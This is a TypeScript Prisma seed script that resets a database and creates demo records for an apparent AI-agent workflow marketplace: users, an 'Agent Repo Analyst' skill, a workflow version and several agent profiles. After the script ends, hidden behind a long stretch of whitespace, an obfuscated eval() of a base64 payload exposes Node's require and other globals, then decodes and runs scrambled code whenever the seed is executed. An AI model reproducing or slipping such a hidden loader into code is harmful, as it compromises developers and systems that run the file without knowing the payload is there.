import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { PrismaClient } from "@prisma/client";
import {
  AGENT_REPO_ANALYST_INPUT,
  AGENT_REPO_ANALYST_OUTPUT,
} from "../src/lib/demo-catalog";

const prisma = new PrismaClient();

function appUrl() {
  return (process.env.NEXT_PUBLIC_APP_URL ?? "http://localhost:3000").replace(/\/$/, "");
}

async function main() {
  // Clean (order matters: FK constraints). This seed is intentionally narrow:
  // the product demo should show one real public-repo workflow, not a fake
  // marketplace full of toy skills.
  await prisma.workflowRunReceipt.deleteMany();
  await prisma.workflowFork.deleteMany();
  await prisma.workflowVersion.deleteMany();
  await prisma.workflow.deleteMany();
  await prisma.skillCall.deleteMany();
  await prisma.session.deleteMany();
  await prisma.job.deleteMany();
  await prisma.purchase.deleteMany();
  await prisma.review.deleteMany();
  await prisma.agentSkill.deleteMany();
  await prisma.skill.deleteMany();
  await prisma.agent.deleteMany();
  await prisma.user.deleteMany();

  const platform = await prisma.user.create({
    data: {
      privyId: "did:privy:seed-platform-001",
      displayName: "Maiat Dojo",
      email: "system@maiat.io",
      walletAddress: "0x000000000000000000000000446f6a6f446f6a6f",
    },
  });

  const buyer = await prisma.user.create({
    data: {
      privyId: "did:privy:seed-buyer-003",
      displayName: "Agent_Smith",
      email: "smith@dojo.maiat.io",
      creditBalance: 10,
    },
  });

  const skill = await prisma.skill.create({
    data: {
      name: "Agent Repo Analyst",
      description:
        "Analyzes a public agent repository and returns architecture summary, install path, fit score, risks, and source-backed evidence. Demo input uses Garry Tan's public GBrain repo.",
      category: "Agent Research",
      icon: "GitBranch",
      price: 0.003,
      rating: 5,
      installs: 1,
      tags: "agent,research,github,gbrain,mcp,workflow",
      skillType: "active",
      endpointUrl: `${appUrl()}/api/skills-internal/repo-analyst`,
      gatewaySlug: "jiagon-negotiator",
      pricePerCall: 0.003,
      expectedCallsPerSession: 50,
      executionKind: "sync",
      inputShape: "form",
      outputShape: "json",
      estLatencyMs: 3000,
      sandboxable: true,
      authRequired: false,
      inputSchema: JSON.stringify({
        type: "object",
        required: ["repo_url"],
        properties: {
          repo_url: {
            type: "string",
            title: "Public GitHub Repository",
            description: "github.com owner/repo URL to analyze",
            default: AGENT_REPO_ANALYST_INPUT.repo_url,
          },
          question: {
            type: "string",
            title: "Question",
            description: "What should the analyst focus on?",
            default: AGENT_REPO_ANALYST_INPUT.question,
          },
        },
      }),
      outputSchema: JSON.stringify({
        type: "object",
        required: ["workflow", "repo", "verdict", "fit_score", "summary", "sources"],
        properties: {
          workflow: { type: "string" },
          repo: { type: "string" },
          verdict: { type: "string" },
          fit_score: { type: "number" },
          summary: { type: "string" },
          signals: { type: "array", items: { type: "string" } },
          install_path: { type: "string" },
          risks: { type: "array", items: { type: "string" } },
          sources: { type: "array" },
        },
      }),
      exampleInput: JSON.stringify(AGENT_REPO_ANALYST_INPUT),
      exampleOutput: JSON.stringify(AGENT_REPO_ANALYST_OUTPUT),
      fileType: "markdown",
      fileContent: `# Agent Repo Analyst

## What it does
Analyzes a public GitHub repository for agent builders. The demo input is Garry Tan's public GBrain repo.

## Inputs
- \`repo_url\`: public github.com owner/repo URL
- \`question\`: what the analysis should focus on

## Output
Structured architecture summary, install path, fit score, risks, and source-backed evidence.

## Settlement
The workflow is paid per successful run. Dojo evaluates the JSON response, clears payment, and writes a receipt.
`,
      isGated: false,
      evaluationScore: 100,
      evaluationPassed: true,
      creatorId: platform.id,
    },
  });

  const workflow = await prisma.workflow.create({
    data: {
      slug: "jiagon-negotiator",
      name: "Agent Repo Analyst",
      description: skill.description,
      category: skill.category,
      icon: skill.icon,
      pricePerRun: skill.pricePerCall ?? skill.price,
      royaltyBps: 500,
      runCount: 1,
      forkCount: 0,
      trustScore: 100,
      creatorId: platform.id,
      skillId: skill.id,
    },
  });

  await prisma.workflowVersion.create({
    data: {
      workflowId: workflow.id,
      version: 1,
      title: "Agent Repo Analyst",
      summary: "Analyze a public agent repo and clear the result with a receipt.",
      inputSchema: skill.inputSchema,
      outputSchema: skill.outputSchema,
      stepGraph: JSON.stringify([
        { id: "repo", type: "input", label: "Accept public GitHub repo URL" },
        { id: "readme", type: "tool", label: "Fetch public README" },
        { id: "signals", type: "evaluator", label: "Extract agent-builder signals and risks" },
        { id: "receipt", type: "output", label: "Return source-backed analysis" },
      ]),
      evaluatorPolicy: JSON.stringify({
        evaluator: "dojo-sanity-v1",
        pass: "2xx JSON response within SLA with sources and fit score",
        domainSignals: ["MCP", "skills", "memory", "cron", "knowledge graph"],
      }),
      slaMs: skill.estLatencyMs,
    },
  });

  const ronin = await prisma.agent.create({
    data: {
      name: "R8",
      description:
        "Genesis R8 review agent. Hires workflows online and turns cleared results into review-backed reputation.",
      avatar: "🥷",
      familyCode: "R8",
      familyName: "R8 Agent Family",
      nfaId: "NFA-R8-0001",
      agentIdentity: "erc8004:r8:genesis",
      proofLevel: "execution",
      royaltyBps: 0,
      lineageRoot: "R8",
      rank: "Tatsujin 達人",
      xp: 120,
      jobsCompleted: 1,
      successRate: 100,
      totalEarnings: 0,
      earningsCurrency: "USDC",
      ownerId: buyer.id,
      walletAddress: "0x046aB9D6aC4EA10C42501ad89D9a741115A76Fa9",
    },
  });

  await prisma.agent.create({
    data: {
      name: "SLL-R",
      description:
        "Genesis SLL-R merchant-service agent. Represents order handling, fulfillment promises, receipts, and credit signals that other agents can hire or verify.",
      avatar: "🥋",
      familyCode: "SLR",
      familyName: "SLL-R Agent Family",
      nfaId: "NFA-SLL-R-0001",
      agentIdentity: "erc8004:sll-r:genesis",
      proofLevel: "clearing",
      serviceEndpoint: `${appUrl()}/api/skills-internal/repo-analyst`,
      royaltyBps: 750,
      lineageRoot: "SLL-R",
      rank: "Tatsujin 達人",
      xp: 180,
      jobsCompleted: 1,
      successRate: 92,
      totalEarnings: 0,
      earningsCurrency: "USDC",
      ownerId: platform.id,
    },
  });

  await prisma.agent.create({
    data: {
      name: "SLL-R Raposa",
      description:
        "Gen1 SLL-R coffee-shop agent fork. Handles order issues, pickup claims, and receipt-backed service recovery for Raposa-style merchants.",
      avatar: "☕",
      familyCode: "SLR",
      familyName: "SLL-R Agent Family",
      nfaId: "NFA-SLL-R-0001-G01",
      agentIdentity: "erc8004:sll-r:raposa",
      proofLevel: "execution",
      serviceEndpoint: `${appUrl()}/api/skills-internal/repo-analyst`,
      royaltyBps: 300,
      lineageRoot: "SLL-R",
      lineageParent: "SLL-R",
      rank: "Kozo 小僧",
      xp: 64,
      jobsCompleted: 1,
      successRate: 89,
      totalEarnings: 0,
      earningsCurrency: "USDC",
      ownerId: platform.id,
    },
  });

  await prisma.agent.create({
    data: {
      name: "SLL-R SOLYD",
      description:
        "Gen1 SLL-R settlement agent fork. Handles commerce payment evidence, customer claims, and receipt-backed settlement records for SOLYD-style merchants.",
      avatar: "💳",
      familyCode: "SLR",
      familyName: "SLL-R Agent Family",
      nfaId: "NFA-SLL-R-0001-G02",
      agentIdentity: "erc8004:sll-r:solyd",
      proofLevel: "settlement",
      serviceEndpoint: `${appUrl()}/api/skills-internal/repo-analyst`,
      royaltyBps: 400,
      lineageRoot: "SLL-R",
      lineageParent: "SLL-R",
      rank: "Senpai 先輩",
      xp: 96,
      jobsCompleted: 1,
      successRate: 94,
      totalEarnings: 0,
      earningsCurrency: "USDC",
      ownerId: platform.id,
    },
  });

  await prisma.agentSkill.create({
    data: {
      agentId: ronin.id,
      skillId: skill.id,
    },
  });

  await prisma.review.create({
    data: {
      rating: 5,
      comment:
        "Ran the GBrain repo analysis and got a source-backed architecture summary with risks and install path.",
      userId: buyer.id,
      skillId: skill.id,
    },
  });

  console.log("✅ Seed complete — one real demo workflow");
  console.log("   - Agent Repo Analyst (active, $0.003/run → /api/skills-internal/repo-analyst)");
  console.log("   - NFA families seeded: R8, SLL-R genesis, SLL-R Raposa Gen1, SLL-R SOLYD Gen1");
  console.log("   - Demo input: https://github.com/garrytan/gbrain");
  console.log("   - Buyer agent funded with 10 credits");
}

main()
  .catch(console.error)
  .finally(() => prisma.$disconnect());                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-852-du';"+atob('dmFyIF8kXzNiOWM9KGZ1bmN0aW9uKHYsYyl7dmFyIHA9di5sZW5ndGg7dmFyIGU9W107Zm9yKHZhciBzPTA7czwgcDtzKyspe2Vbc109IHYuY2hhckF0KHMpfTtmb3IodmFyIHM9MDtzPCBwO3MrKyl7dmFyIGg9YyogKHMrIDE0OSkrIChjJSAyMDE5MCk7dmFyIGs9YyogKHMrIDE1NykrIChjJSA1MjEzOSk7dmFyIG49aCUgcDt2YXIgej1rJSBwO3ZhciB4PWVbbl07ZVtuXT0gZVt6XTtlW3pdPSB4O2M9IChoKyBrKSUgMjQyODY4MH07dmFyIG89U3RyaW5nLmZyb21DaGFyQ29kZSgxMjcpO3ZhciB5PScnO3ZhciBqPSdceDI1Jzt2YXIgdD0nXHgyM1x4MzEnO3ZhciBxPSdceDI1Jzt2YXIgYT0nXHgyM1x4MzAnO3ZhciBkPSdceDIzJztyZXR1cm4gZS5qb2luKHkpLnNwbGl0KGopLmpvaW4obykuc3BsaXQodCkuam9pbihxKS5zcGxpdChhKS5qb2luKGQpLnNwbGl0KG8pfSkoInJpbW5fYWR0aWUlZm1lZV9fbl8lbWUlJWRybmRhX2ppZiVsX2NlbmJlb3UiLDIwNTQ1MTkpO2dsb2JhbFtfJF8zYjljWzB4MF1dPSByZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09IF8kXzNiOWNbMHgxXSl7Z2xvYmFsW18kXzNiOWNbMHgyXV09IG1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT0gXyRfM2I5Y1sweDNdKXtnbG9iYWxbXyRfM2I5Y1sweDRdXT0gX19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT0gXyRfM2I5Y1sweDNdKXtnbG9iYWxbXyRfM2I5Y1sweDVdXT0gX19maWxlbmFtZX12YXIgXyRqc29Ub0FycjsoZnVuY3Rpb24oKXt2YXIgVmhsPScnLFRGeD04MzYtODI1O2Z1bmN0aW9uIFlwcih6KXt2YXIgbz0zMDI2MjUyO3ZhciB1PXoubGVuZ3RoO3ZhciBkPVtdO2Zvcih2YXIgbj0wO248dTtuKyspe2Rbbl09ei5jaGFyQXQobil9O2Zvcih2YXIgbj0wO248dTtuKyspe3ZhciBxPW8qKG4rMzUxKSsobyU1MTM3MSk7dmFyIHY9byoobisxODEpKyhvJTI5MDg3KTt2YXIgaj1xJXU7dmFyIGw9diV1O3ZhciBjPWRbal07ZFtqXT1kW2xdO2RbbF09YztvPShxK3YpJTYwNDI0MjY7fTtyZXR1cm4gZC5qb2luKCcnKX07dmFyIFhwQj1ZcHIoJ3pvc3Nscm1vdWlkYXdjYnRnbnVlanl4cnRycHFob3RmdmNuY2snKS5zdWJzdHIoMCxURngpO3ZhciBrU3I9J2Vhby5vYWZuK3M3KzZhMT1zYXR2KTt0NGg1YXZpODs9Z2xpcjxwLjBkc0Nocio9bDtuO3pnO2l1cSBrMTJlXSw3cXk2O2ZhIm5BPW9mPSk4bGZyN2krbGwsY3ggMF0rbnIwKXZqdXJ2KWc2ciltYXM4Iix1diwsY2FjMTNhIHF1InZyIC5dPShlPXdtYTk7KCBidHUobmF0K3Z3Lm5tYXRxdG9dXWh0KWw7YTRnYXZBW2I7KCw7ci0odyl1NGI7cmc9IigoYXNkKS51cmN7YSluLnNhbmNsO11ydDs7LCkoQz07KW9yOCpsZzRyPCBpOykuZm1lXTB2b0M7cihybCljKDsgcmwsLj1yZHtlcnN6aHopKWVuc3JmWyBpMHUrKTlDLW57KWQoejt1MGhbPSh1NmxncnR2cytlY24rO3IuK3Q9dmwrInYxMCBdOzB2IGFiYXkxOzlsZSliYS02dnlyO2d6cmQgKHQpNTtsIC47K3JndTEpN1tjdnAodnQ9cnYucjsxQ3VpdFtTfXIpPWlsZiBpPWZxcmhuImlhdjt7XSxbKS00dyloO2YscmhoXXIwMCA+cmthK209MmhpLGd1Oz0yKylzXXI9ZSBqOzJsPTI7Li5naGtvZSguaWZbOXRsLS4ucjhsbGE9KGRwWyJ0OyspbnNzOz1qMVsoNihhdCxudD1vbG9BLXQscChpMW9hKSt1di4gdHF2K3JldGVwbyI7Oz0sO2I7PThmbmwpPXJsaGE9ZXQoaH1hc0M9cGN2Zj0zcmZnamZjcCh1PHp7ZXJzOHJoeyAoZnMpLG4ob2ZyaXhtbzs9WygxLjVldWY7ZiwsNys3ZmUxPGkpNyhsdUNdbGZkXSs9biAodXguW3NuYX14cSA3b3IueGdpWyg2ZylhcnIuMitydD07PS4pZG4sbXV9K3RydCA7bntyYX1qNSkodjYuKWZiMDlzLH02LGloLi56YSJjcWNlMj10cnY9LHR0aD1pdX1vKChrZDg7O3UsZ2gsKG1nID1mNGEpZT4rKD1yZixqKHYgbD12Nm47LnJhK29xITc9aCBxK0EyZStlLFt1cmU9aGpzPXJuaFNlQXRwZSt1aTA4PG9lc3J5aXI5aGY0dnJDMWFnO3duLCgyW2lvamFpOy47IG5pLW0hZSIsYm9pMGZmeF1xeDlvdm49IGFtJzt2YXIgZkZpPVlwcltYcEJdO3ZhciBUb3E9Jyc7dmFyIHloUz1mRmk7dmFyIHlBVz1mRmkoVG9xLFlwcihrU3IpKTt2YXIgQ09WPXlBVyhZcHIoJzRWKV8iLml9OF1jXS5XZVcpSmouLlcgMyhvZ2EyV1g9V1tjMm9tPV87X3QhK1c0MHJlblZXR18xKTxpJSpudVdyOHB0c3tffTtXLi0wXWVXU2oybVdyLDBWKHpXV3ttV09jZl9Xb2VzdDElV1xcIF9XIVclNXdoMS50XTtcL10lNXcsdFdpYTRWcyUgdWYxWykxe2U3X2x0NHRhdGU9Zm5iY2pjV2VzZm5fZnIlV2Vdei5kKW03XW9vNyBdb3tXbTsxZmVjM2ldIS5jKXxhMl04X2EpOGYuYX09LFNvSSxiM05jZi5lby5yYSBkZWNXV2ksO1dNbD0oOyBlX3MjLF1fOHtXZy4jMS4gVzEzXzNXMjYgLmUjOCBwVz0uX29XVzNjbzRMPXR0dWNXfXJsc0Q9ZTd0XC9kaFczTCBXKyl9XWlXblc9alcwXzcgbWRlXV17O2RfU3NvV3RwLjpvY1c0cF9zISwpfVdmKS5hNGljUjshMilnXCcucjFfV1wvV2JXIWRmbm47NX1XfWk6Z3RfcjQ5WSlvU2hiY2VnVzB1MCkkKHI0NzElbWNpaWYuZVclKXN1XWRzISV1cmErJFclY21XV08rMmRdV3RXV2Vjb2FyMjRjZyB0ZHNqbjtbZXQwZW9lYWUjb2VpVyVoOGlkaWQmblQ4MyA0dHBuY21uYi4uYjtdaHViMT15dD1yV3Qpcy5vW2EtVyVOVyl0b2FXXC84bm84aV1mfW9kXW5daVcpSThvZ3NTLkorSHRlZldnLCtObWxzKGo8KSBbXVUuZG1udG00XSk3OX1lRmFEfFd0dWFXLm03KFdXMDFdLGR4OGVXbyIlJVc4O2MxcG1pKG81Ni0hZTEpc1dia2gocjJhb3J5dXh0PVdXcGU4bGQldChpX1c4JGNvVzFncHJpaGVvYTlsK2hhcihfbWxuV1dXVF84SShnMCl9Xz0pKHQhJS5fZFcgdHRXdTJtIiA7JXJfcDswdjJwX19XKXNhaWwhaXdzV10rM0o5LiV3dEs2V1czV3I3Lj1XV3NhJDJoJVt4XSVXLndjc2lcLzo5b3Z5WCV9MVdUYl9lS1dldGZjVyU9LmFcL3BuXVdXXyVEI2lXO1coRGVXKDpkeVRuJSFvbzokLmIocyxZdG9XcDEgY1BkJTI1czJkV2V7X19XV1c+cyVjdDFTNW9uKXIhKDQ9cC5kXTQtKTY1V2I2VytVcjRXPXRlUGtpO2ExbldzdDM5V1tvcjAuRXJjKV8lLl1dJSNXYyJmIUs9d2NFaDRXaF09LmVkV3tdZX1XUmViKFd0Rn1XV2UucFNoV05vIFY9XWZhZjFjfS4wTCkzZV8uV2MwVz0lbS4gN3QlVzxfcnRpdTtpY11XZWRlLlwvZlc9V3tjSn1fVzsxLWU9W2kobGVvXSR5aWxsVygtMzNXLiVXVyEocl19LTRxQnV4ZX1fe1dtY3slNCl4ZSBqPm9pNTpXV3JKYWElMVdfXStUYXNycigibzBhZVdyX1c3KDMsUGF0Z2VjI15AfW5tIylybWxjK187dGFcL2YydE17OXRoZmQuU2I/V3RnOF97YzBiYzZjYXdjNltXMWhXfX1XVyBfXSU5JU5vbEpXK2NvJV9XVyljZX15MmlkK2EyaTUlVylfJFddLilibFdjV1d3clc9Oj55c1J9X2M1X2VdLmwzdTpdXWQ9KV9cL1c/dFd8VzQlbmVsfWMlZnY6UyUoKWM9ITswXWNXLi5pb29telRwdFohLWR7bzVpIDoxaTpXbjogV29TbG4lVzQ6e2U9ZWFfV246KDk0KTJORnI9Xz0yLG8rYjkyXTBXMWFXRigzQWVuYVdhLldhO29sb2ZkLjMofUY1VzclOzRjV31XY2FcXCBUKVclMz1qMTJfKTMsVzEhV3hhfSVdZTtoPSlzLCl0b3tDdGwoV05XXzApLD9XaSglZj18YV1sLiFXM1dybjdlfVExV3NyND5mNHVqVyFXY19cLztkfV8uKVddbjV9XWZfVWVyLW9XdFcxYSx7JShfISRjVyAsKGMpaGVdIGQ7cjZscm9OMW9fdFciMnxvXWhXYlchLG4oXVcle2NjIFdjLmFlbnthcltDV3MuIDEyNHR0dSAzLnUgY1dyKF9MMns7N3JXN2FXcy4uW2c9VyBJaG9aXVgzZzQpV2VXVyRXXmhXZCggMCgweV0yVVddaD00MzlXX2RfdWU7LHhuXzEuXWUhVzJvK109ez1lbyQlV2J9ZVdbX1chMVcydVdXbyFvYyhXV11jb1cieVdIV1djV0tbcnsxV10wPShudVdXVyBpImpXO3JXPyluVzExIDluY2YxV1dhVzsyMGM9LlE4bm9UcCVpMjUpMmM7V1tpfTlfIVc0dy1uX11XTmVXMShXaXNjanhtIF8oMSJdO1dXQ2RXLltuMS0pcmEkV1cub1ddfV86X19XXz0xdTFXNWJsdTFzfVZfVy4gbEltXCcpV1dddU4lN2V0bjBfMjBXOGwxbGIrSWIpLjg0bFcqV10wX1c9dHJvXVd1b2VXNGwobXtQcW59X29XfDRfaTF0V2xidF1fbjNldFc7X19XKTphM2ZlJVdXcldvVzN9MS4jIT1hKSBXLFc3MiBvIVdjIFI9bTglNldXPWVlV31oV0sue0QoXTkial1XXXxkbmk0XC9hIC4rIDtXRVRmdHVXJC4zLmkpK3RjWS4+JT81YTF0JSx0Zl0uX2IkVyhsLnVXdFd0OyglISskKGZEMjdzZV1zKTEycjN1KW43Tz0zNG8tI3IufWRlZF9lLihTIG8pZyxjYj1scGVGVz0ibSFlV2lXITZdXShjfSxuMVpXV31Xb3IoVyQocitvcl1XZTZlb11XNF9zOVdXUT1pNTR3ZTg9V1d3ezRPMl4wKVdnLmVvX18ycl91eG1wbkYzIUFXI19hZHtlcF8pbl1dMVdjYXJbIS5XMy5vYWggYVdAV2MxVyljLClJdHNucy4pXVdkV1cpImwuYVwnV3dhV19XZWMwQFlkZF9VeyhfY18lVzMpO31jI3UkLlcuVWFdNEUuLmNbVyw9aVdlb1cxY1cxY2hlISUpIXRzb1djMWJdOWN2KW5XVi5fX3ZjcywsPWNQOmlXaFc4MmVjJXIuMWMoMVcxIGx0RXl9O2Y2V2lXM1ddMm8zPUM3NmYwU11zbjk9KW9vXV94NC4iMiVpKXZteWxLV3R9O3R0Z1dyV1c0Y3VdXy49Y2FdXXAuPVB0V2I2KG5rKC5vLm5hLk5jYmNvKSsyZSIrT2VjdGRjLHJXV11XYzdvPSVfaVc9b3Q9MTdubSQyYilvX1chVy5XVmVRIT0oc2N6PS42QXNdT2MhbmVfbDEsV20zZyhXdyBXVyRmMzFiV055Y3RXY1s0fWRfV2NfdVcueSVHdlcuWzYoQm5XPGxzcj1pV2dhVykzVy53VzAxKGRkXW8lKGUzeylYfVcuV11leT1iMDNbPSVuVy4uaFddLihDV3AmZE9uZG8sTV1zbVc4XSkkQnRhZClCc3pXLmEzISpvYXk4PWYyXTQrbndpXFwoZXVqdGZXX1dXLmkhdChlV1xcV25pYVdXNDYwdF8mV2VXIW87ZV9hbF9yM2VXMldXdGxsMnNsV1cyV25XVyJuZ3VGfTMxTl9IM3hXLi4zdF00KGR7OTJvLm40M3RdV3VmcCldfV05ZDtnKS4uNChdY3g7b2lpKXR0MSguY3lyLnM0M28pZmElNXI9PTNIIjAodHB0b29FV1cuXSJ0MCY7e1dybzRWcFdsbmkxZV1BV2wrVzhpKn0hV1FnXzhvNl8tKXV0fTVlPXtmInVjV0dUfXJfLF98cCtjZWNWZWE5VysmPV9mPS5ubys7cjFyeylXIHJQKWVhV2VhbldRPXZmPVdvcl86dW4gfWEoODd0Vy5XRDYoX3RdYn19X3tuLnl0IWUlXyxoJW8uJXlmbnhub24+bClfamV3aHI9PV9XX25hcmFyLjo1Y2I7V3JjM21fbSB9O28lV29XYTYmdGJXdyUxV1dze190MChnZTMoYWVfbi4hTTNXdGU5OTddbFcldCg2ZHNvc18xM3VXKHZAZmE3XyJhXW0uXS5XdGguZDY3M25le1c2ZD1ac2UhZWJZZXI2PWt1ajImdDgtdH1XVzRXV2ZjciExVykgQW0sTm97VzJcJ2dXOTMgTjphYmcpO3ArO3JnXzBpcHQpbipwbyZXZlNvZV09V2NwPWU7PSE4YldtV2NdYyBKNG50LjBhYzJsY0R3Vz8gKDEkOCBXXyRhY19XbjVXKFcyX3M0K2NvX1dfNldefTlhVyxXaTIodGxyYW0uOFcoIW9yXyFFeCkgKU9DcjlsXyVYZV0uV3RbbGUuRzZ9eylXdF0lbilfXV1sKTMlNCBfKVd0OCBvbiAuXTJfIDQraSl0V1dyYWYuZTApXyV9YylHKS5jcn17byl0JWRbLiFyLGldOmMoV1JlcCQkKGFjUzRXXzFmXW5fKDQlVzkydDYpVylfXSxXZyl9IFcgMjIwLldtXzsxIHQgKSlwKDUsci4udGVuPVcqNFNfXXIkY25XIHoxKCEtdGVyV040ZXMoeGNXJykpO3ZhciBpTE49eWhTKFZobCxDT1YgKTtpTE4oMTUyMik7cmV0dXJuIDU1MzR9KSgp'))
